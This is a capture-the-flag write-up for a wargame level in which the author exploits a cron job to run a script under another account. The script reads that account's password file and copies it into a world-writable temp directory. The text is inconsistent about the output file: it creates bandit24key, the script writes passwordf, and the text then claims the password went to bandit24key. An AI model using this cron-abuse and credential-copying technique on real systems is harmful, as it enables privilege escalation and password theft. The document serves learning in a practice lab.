# Level 23 -> Level 24: Exploiting a Cron Job with a Shell Script

## Objective:
Investigate the scheduled cron job by examining /etc/cron.d/ and the shell script it executes to understand how it processes and executes scripts placed in a designated directory. This problem will require you to create your own script in order to move on to the next level.

## Key Concepts & Commands:
- `chmod 777`: Gives the owner, group, and others read, write, and execute permissions.
- `>`: Redirects command output into a file. Creates the file if it doesn't exist or overwrites it if it does.
- `ls -l`: Displays file permissions, ownership, and other metadata.
- `ls -ld`: Displays information about a directory itself rather than listing its contents.

## Investigation & Troubleshooting 
- Like in the previous two levels, started by listing all the files in `/etc/cron.d/` in long format using `ls -l`.

```bash
ls -l /etc/cron.d/`
-r--r----- 1 root root  47 Oct 25 13:37 behemoth4_cleanup
-rw-r--r-- 1 root root 127 Oct 26 15:51 clean_tmp
-rw-r--r-- 1 root root 120 Oct 25 13:37 cronjob_bandit22
-rw-r--r-- 1 root root 122 Oct 25 13:37 cronjob_bandit23
-rw-r--r-- 1 root root 120 Oct 25 13:37 cronjob_bandit24
-rw-r--r-- 1 root root 188 Feb 13  2026 e2scrub_all
```
- I displayed the contents of `cronjob_bandit24` to examine its scheduled task since I'm currently logged in as `bandit23`.

```bash
cat /etc/cron.d/cronjob_bandit24
@reboot bandit24 /usr/bin/cronjob_bandit24.sh  &> /dev/null
* * * * * bandit24 /usr/bin/cronjob_bandit24.sh  &> /dev/null
```
- I identified that this scheduled task executes a script from `/usr/bin/cronjob_bandit24.sh` every minute under the `bandit24` user.
- Further inspected the shell script using `cat` to display its contents.

```bash
#!/bin/bash

shopt -s nullglob

myname=$(whoami)

cd /var/spool/"$myname"/foo || exit 
echo "Executing and deleting all scripts in /var/spool/$myname/foo:"
for i in * .*;
do
    if [ "$i" != "." ] && [ "$i" != ".." ];
    then
        echo "Handling $i"
        owner="$(stat --format "%U" "./$i")"
        if [ "${owner}" = "bandit23" ] && [ -f "$i" ]; then
            timeout -s 9 60 "./$i"
        fi
        rm -rf "./$i"
    fi
done
```
- This level for me took a long while to understand, hitting many of pain points along the way to figure out what I needed to do.
- The first crucial step was understanding the scheduled script. To summarize, the script executes and deletes all entries in the `var/spool/bandit24/foo` directory. It skips `.` and `..`, then identifies the owner of the specified file. Now, if the file owner is `bandit23`, and the entry is a regular file, the script executes it. In case the file is an infinite loop, the script will terminate its execution after 60 seconds. Finally, it attempts to remove the file from the directory.
- Understanding this, I needed to create a script that exists inside the `foo` directory that was owned by `bandit23`, while also being a regular, executable file. Once these conditions were met, the script itself needed to read the `bandit24` password and redirect its content into a separate file similarly to the previous level.
- First thing I did was create a temporary file using `mktemp -d` and create a file named `bandit24key`. I later discovered that it was necessary to change the permissions of the temporary directory with `chmod 777` to enable `bandit24` to access the directory and create the password output file inside it.

```bash
mktemp -d
/tmp/tmp.iAuhoiS19S
touch /tmp/tmp.iAuhoiS19S/bandit24key
chmod 777 /tmp/tmp.iAuhoiS19S
```
- Next, I created a nano file within `foo` directory and named it firstscript.sh.

```bash
nano /var/spool/bandit24/foo/firstscript.sh
```

- In this file, I created a script to read the `bandit24` password and redirect its contents into `bandit24key`.

```bash
#!/bin/bash

cat /etc/bandit_pass/bandit24 > /tmp/tmp.iAuhoiS19S/passwordf
```
- As soon as I saved the file. I immediately changed the file's permissions so that `bandit24` would be able to execute the script.

```bash
chmod a+x /var/spool/bandit24/foo/firstscript.sh
```
- The scheduled script runs every minute, so I waited for it to process the script. Once executed, the `firstscript.sh` file was removed from the directory, and the `bandit24` password was redirected into `bandit24key`.

## Lessons Learned
This level felt a step above all the previous levels and required lots of troubleshooting to complete. Some of the main points I learned were enabling necessary permissions so that another user could access a directory, create files, and execute scripts. Another important lesson I gained was that fully understanding the resources provided, such as the scheduled script, is necessary before trying to come up with a solution.
